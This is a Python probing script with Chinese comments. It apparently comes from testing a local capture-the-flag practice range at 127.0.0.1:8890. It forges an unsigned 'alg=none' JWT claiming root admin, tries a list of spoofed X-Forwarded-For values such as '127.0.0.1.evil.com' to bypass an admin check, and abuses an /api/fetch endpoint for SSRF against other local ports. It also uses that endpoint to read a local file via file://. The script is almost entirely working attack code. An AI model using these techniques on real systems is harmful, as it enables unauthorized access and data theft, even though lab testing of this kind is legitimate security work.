#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""独立探查 127.0.0.1:8890：不调 /__level。
聚焦尚未被既有 finding 覆盖的面：
 1) L1 /admin 的 XFF 判定到底多宽松（前缀/端口/伪造后缀/localhost 变体）
 2) /api/fetch 的 SSRF 是否可横向触达共存的 8899 产品 API（及 3000/8080）
 3) JWT 轴 flag 是否真的不存在（源码 JWT_FLAG 从未被任何端点返回）
"""
import json, base64, urllib.request, urllib.error

BASE = "http://127.0.0.1:8890"

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

def jwt_none(payload):
    h = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."

def req(path, method="GET", token=None, body=None, headers=None, timeout=8):
    hdrs = dict(headers or {})
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        hdrs["Content-Type"] = "application/json"
    if token:
        hdrs["Authorization"] = "Bearer " + token
    r = urllib.request.Request(BASE + path, data=data, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, "EXC: %s" % e

tok = jwt_none({"sub": "root", "role": "admin", "tenant": "t0"})

print("== [0] /health ==")
st, b = req("/health"); print(st, b.strip())
print("(forged alg=none token built, sub=root role=admin)")

print("\n== [1] /admin X-Forwarded-For 宽松度矩阵 (L1: startswith 127.0.0.1 或 lower==localhost) ==")
for xff in ["127.0.0.1", "127.0.0.1:80", "127.0.0.1.evil.com", "127.0.0.10",
            "127.0.0.1, 10.0.0.1", "localhost", "LOCALHOST", "127.0.0.2", "10.0.0.1", ""]:
    st, b = req("/admin", headers={"X-Forwarded-For": xff})
    flagpart = ""
    try:
        j = json.loads(b); flagpart = j.get("flag") or j.get("error", "")
    except Exception:
        flagpart = b[:60]
    print("XFF=%-22r -> %s  %s" % (xff, st, flagpart))

print("\n== [1b] /admin 无 XFF 头 ==")
st, b = req("/admin"); print(st, b.strip()[:120])

print("\n== [2] /api/fetch SSRF 横向触达共存的本地其它服务 (伪造 JWT 即可) ==")
targets = [
    "http://127.0.0.1:8899/health",
    "http://127.0.0.1:8899/api/config",
    "http://127.0.0.1:8899/",
    "http://127.0.0.1:8890/api/internal/debug",
    "http://127.0.0.1:3000/",
    "http://127.0.0.1:8080/",
]
import urllib.parse as up
for t in targets:
    st, b = req("/api/fetch?url=" + up.quote(t, safe=""), token=tok)
    try:
        j = json.loads(b)
        inner = j.get("status"); body = (j.get("body") or j.get("detail") or "")[:180].replace("\n", " ")
        print("fetch %-38s -> outer %s inner=%s body=%r" % (t, st, inner, body))
    except Exception:
        print("fetch %-38s -> outer %s raw=%r" % (t, st, b[:120]))

print("\n== [3] JWT 轴 flag FLAG{jwt_alg_none_5c31} 是否可达（源码仅定义未返回）==")
for path in ["/api/user/profile", "/api/orders/1", "/api/orders/3",
             "/api/fetch?url=" + up.quote("http://127.0.0.1:8890/health", safe="")]:
    st, b = req(path, token=tok)
    hit = "jwt_alg_none" in b
    print("%-45s -> %s  contains_jwt_flag=%s" % (path, st, hit))

print("\n== [4] file:// 读本地文件仍可用（L1）==")
st, b = req("/api/fetch?url=" + up.quote("file:///D:/Artex/tools/range/_run.out.log", safe=""), token=tok)
try:
    j = json.loads(b); print(st, "inner", j.get("status"), repr((j.get("body") or j.get("detail") or "")[:120]))
except Exception:
    print(st, b[:150])
